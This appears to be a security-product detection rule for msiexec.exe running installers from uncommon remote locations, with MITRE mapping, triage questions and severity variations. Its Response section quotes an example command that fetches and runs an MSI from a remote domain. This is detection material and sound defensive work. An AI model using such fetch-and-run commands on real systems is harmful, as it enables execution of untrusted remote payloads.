# Msiexec execution of an executable from an uncommon remote location

ID: analytics/msiexec-execution-of-an-executable-from-an-uncommon-remote-location
Severity: Informational
Type: analytics_bioc
MITRE: System Binary Proxy Execution: Msiexec (T1218.007)
Tactics: Stealth (TA0005)
Data sources: XDR Agent
Tags: LOLBIN Execution Analytics

Msiexec is the command-line utility for the Windows Installer. Adversaries may abuse msiexec.exe to proxy execution of malicious payloads from remote locations.

## Goal

Evading security controls and executing arbitrary files from the web.

## Response

Monitor the command-line arguments of msiexec.exe, For example, the command line - msiexec /i http://some_domain.com/www/executable.msi can be legitimate or malicious. Validate the following criteria, if none of them are correct, follow incident response procedures: Check execution of msiexec and the IP/Domain that used. Is the URL that is encoded in the command line trusted. Is executed DLL or MSI file known as legitimate. Is the initiating process legitimate and the user running it knows of its use.

## Variation 1: Msiexec execution of an executable from an uncommon remote location by an RMM tool

Name: Msiexec execution of an executable from an uncommon remote location by an RMM tool
Severity: High
Description: Msiexec is the command-line utility for the Windows Installer. Adversaries may abuse msiexec.exe to proxy execution of malicious payloads from remote locations. This process was executed by a Remote Monitoring & Management tool.

## Variation 2: Msiexec execution of an executable from an uncommon remote location with a specific port

Name: Msiexec execution of an executable from an uncommon remote location with a specific port
Severity: High

## Variation 3: Msiexec execution of an executable from an uncommon remote location without properties

Name: Msiexec execution of an executable from an uncommon remote location without properties
Severity: Medium
Description: Msiexec is the command-line utility for the Windows Installer. Adversaries may abuse msiexec.exe to proxy execution of malicious payloads from remote locations. Execution without properties is more common in malware.
